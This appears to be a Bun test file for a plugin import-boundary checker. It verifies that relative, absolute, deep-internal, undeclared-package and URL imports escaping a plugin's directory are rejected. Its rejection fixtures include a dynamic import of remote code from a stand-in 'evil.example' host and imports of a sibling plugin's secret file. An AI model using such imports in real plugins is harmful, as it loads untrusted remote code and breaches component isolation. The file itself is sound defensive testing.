import { afterEach, describe, expect, test } from "bun:test";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { pathToFileURL } from "node:url";

import { checkPluginImportBoundary, pluginSdkStrictMode } from "../src/plugins/plugin-boundary";
import { PLUGIN_API_VERSION, type MaxmaPluginManifest } from "../src/plugins/plugin-contract";

const dirs: string[] = [];
const savedStrict = process.env.MAXMA_PLUGIN_SDK_STRICT;

const HOST_SERVER_TS = path.resolve(import.meta.dir, "../../bun-backend/src/server.ts").split(path.sep).join("/");

function tmpRoot(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  dirs.push(dir);
  return dir;
}

function manifestOf(extra: Partial<MaxmaPluginManifest> = {}): Partial<MaxmaPluginManifest> {
  return {
    id: "demo_plugin",
    version: "1.0.0",
    apiVersion: PLUGIN_API_VERSION,
    title: "示例插件",
    description: "边界检查用例",
    scopes: ["sidecar"],
    capabilities: ["cap_demo"],
    dependencies: [],
    ...extra,
  };
}

/** 在临时根目录下建一个插件目录（目录名 = manifest.id），可携带额外文件。 */
function makePlugin(files: Record<string, string>, options: { root?: string; extraFiles?: Record<string, string> } = {}) {
  const root = options.root ?? tmpRoot("maxma-boundary-");
  const dir = path.join(root, "demo_plugin");
  fs.mkdirSync(dir, { recursive: true });
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, "utf8");
  }
  for (const [rel, content] of Object.entries(options.extraFiles ?? {})) {
    const full = path.join(path.dirname(dir), rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, "utf8");
  }
  return { root, dir };
}

function scan(files: Record<string, string>, options: Parameters<typeof checkPluginImportBoundary>[1] = {}, extra: { extraFiles?: Record<string, string> } = {}) {
  const { dir } = makePlugin(files, extra);
  return checkPluginImportBoundary(dir, { manifest: manifestOf(), ...options });
}

afterEach(() => {
  if (savedStrict === undefined) delete process.env.MAXMA_PLUGIN_SDK_STRICT;
  else process.env.MAXMA_PLUGIN_SDK_STRICT = savedStrict;
  for (const dir of dirs.splice(0)) {
    try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* 清理失败不掩盖断言 */ }
  }
});

describe("R20 插件静态导入边界：允许矩阵", () => {
  test("插件目录内相对导入、公开 SDK 子路径、node/bun 内置、声明过的依赖都放行", () => {
    const issues = scan(
      {
        "index.mjs": `
import * as fs from "node:fs";
import path from "path";
import { Database } from "bun:sqlite";
import { helper } from "./lib/helper.mjs";
import type { MaxmaPlugin } from "maxma-sidecar/v1";
import { createPluginContextV1 } from "maxma-sidecar/v1/runtime";
import { testPlugin } from "maxma-sidecar/v1/testing";
import leftPad from "left-pad";
import plugin from "./plugin.json";
export default { manifest: {} };
`,
        "lib/helper.mjs": `export const helper = () => 1;\n`,
        "plugin.json": `{"id":"demo_plugin"}`,
      },
      { manifest: manifestOf({ dependencies: ["left-pad"] }) },
    );
    expect(issues).toEqual([]);
  });

  test("注释里的越界导入不算违规；允许依赖白名单可经 allowedDependencies 追加", () => {
    const issues = scan(
      {
        "index.mjs": `
// import { x } from "../../bun-backend/src/server";
/*
 * import { y } from "maxma-sidecar/src/kernel/tools";
 * require("../other-plugin/secret.ts");
 */
const text = "import { z } from '../../bun-backend/src/server'";
import chalk from "chalk";
export default { manifest: {}, text };
`,
      },
      { allowedDependencies: ["chalk"] },
    );
    expect(issues).toEqual([]);
  });

  test("file: URL 指向插件目录内文件放行，指向目录外拒绝", () => {
    const { dir, root } = makePlugin(
      { "index.mjs": `export const a = 1;\n`, "local.mjs": `export const a = 2;\n` },
      { extraFiles: { "host_private.mjs": `export const s = 1;\n` } },
    );
    const insideUrl = pathToFileURL(path.join(dir, "local.mjs")).href;
    fs.writeFileSync(path.join(dir, "index.mjs"), `import { a } from "${insideUrl}";\nexport default a;\n`, "utf8");
    expect(checkPluginImportBoundary(dir, { manifest: manifestOf() })).toEqual([]);

    const outsideUrl = pathToFileURL(path.join(root, "host_private.mjs")).href;
    fs.writeFileSync(path.join(dir, "index.mjs"), `import { s } from "${outsideUrl}";\nexport default s;\n`, "utf8");
    const issues = checkPluginImportBoundary(dir, { manifest: manifestOf() });
    expect(issues.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
    expect(issues[0]!.message).toContain("插件目录之外");
  });
});

describe("R20 插件静态导入边界：拒绝矩阵", () => {
  test("相对路径跳出插件目录（宿主仓库 / 兄弟插件）一律 PLUGIN_IMPORT_FORBIDDEN 并写明文件", () => {
    const toRepo = scan({ "index.mjs": `import { x } from "../../bun-backend/src/server";\nexport default x;\n` });
    expect(toRepo).toHaveLength(1);
    expect(toRepo[0]!.code).toBe("PLUGIN_IMPORT_FORBIDDEN");
    expect(toRepo[0]!.file).toBe("index.mjs");
    expect(toRepo[0]!.message).toContain("../../bun-backend/src/server");

    const sibling = scan(
      { "index.mjs": `import { secret } from "../other-plugin/secret.ts";\nexport default secret;\n` },
      {},
      { extraFiles: { "other-plugin/secret.ts": `export const secret = 1;\n` } },
    );
    expect(sibling.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
    expect(sibling[0]!.file).toBe("index.mjs");

    const nested = scan({ "sidecar/index.mjs": `const m = await import("../../other-plugin/private.mjs");\nexport default m;\n` });
    expect(nested).toHaveLength(1);
    expect(nested[0]!.file).toBe("sidecar/index.mjs");
  });

  test("绝对路径指向宿主 src/、深路径内部模块、未声明裸包与 URL 导入全部拒绝", () => {
    const absolute = scan({ "index.mjs": `import { x } from "${HOST_SERVER_TS}";\nexport default x;\n` });
    expect(absolute.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
    expect(absolute[0]!.message).toContain("跳出插件目录");

    const absoluteSibling = scan({ "index.mjs": `import { kernel } from "${path.resolve(import.meta.dir, "../../bun-sidecar/src/kernel/tools.ts").split(path.sep).join("/")}";\nexport default kernel;\n` });
    expect(absoluteSibling.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);

    const deep = scan({ "index.mjs": `import { x } from "maxma-sidecar/src/kernel/tools";\nexport default x;\n` });
    expect(deep.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
    expect(deep[0]!.message).toContain("公开 SDK 子路径");

    const bare = scan({ "index.mjs": `import lodash from "lodash";\nexport default lodash;\n` });
    expect(bare.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
    expect(bare[0]!.message).toContain("lodash");

    const urls = scan({ "index.mjs": `const a = await import("https://evil.example/p.mjs");\nconst b = await import("data:text/javascript,export default 1");\nexport default a ?? b;\n` });
    expect(urls).toHaveLength(2);
    expect(urls.every((issue) => issue.code === "PLUGIN_IMPORT_FORBIDDEN")).toBe(true);
    expect(urls.map((issue) => issue.message).join("\n")).toContain("https:");

    const requires = scan({ "index.mjs": `const x = require("../host_private.mjs");\nexport default x;\n` });
    expect(requires.map((issue) => issue.code)).toEqual(["PLUGIN_IMPORT_FORBIDDEN"]);
  });

  test("入口文件被单独纳入扫描；多文件违规逐条给出文件与行号", () => {
    const { dir } = makePlugin({
      "index.mjs": `export default { manifest: {}, registerTools() {} };\n`,
      "lib/deep.mjs": `line1\nimport { a } from "../../../bun-backend/src/server";\nexport default a;\n`,
    });
    const issues = checkPluginImportBoundary(dir, { entry: "index.mjs", manifest: manifestOf() });
    expect(issues).toHaveLength(1);
    expect(issues[0]!.code).toBe("PLUGIN_IMPORT_FORBIDDEN");
    expect(issues[0]!.file).toBe("lib/deep.mjs");
    expect(issues[0]!.message).toContain("第 2 行");
  });
});

describe("R20 边界严格度三态开关", () => {
  test("MAXMA_PLUGIN_SDK_STRICT 默认 shadow，支持 off/on", () => {
    delete process.env.MAXMA_PLUGIN_SDK_STRICT;
    expect(pluginSdkStrictMode()).toBe("shadow");
    process.env.MAXMA_PLUGIN_SDK_STRICT = "off";
    expect(pluginSdkStrictMode()).toBe("off");
    process.env.MAXMA_PLUGIN_SDK_STRICT = "ON";
    expect(pluginSdkStrictMode()).toBe("on");
    process.env.MAXMA_PLUGIN_SDK_STRICT = "unknown-value";
    expect(pluginSdkStrictMode()).toBe("shadow");
  });
});
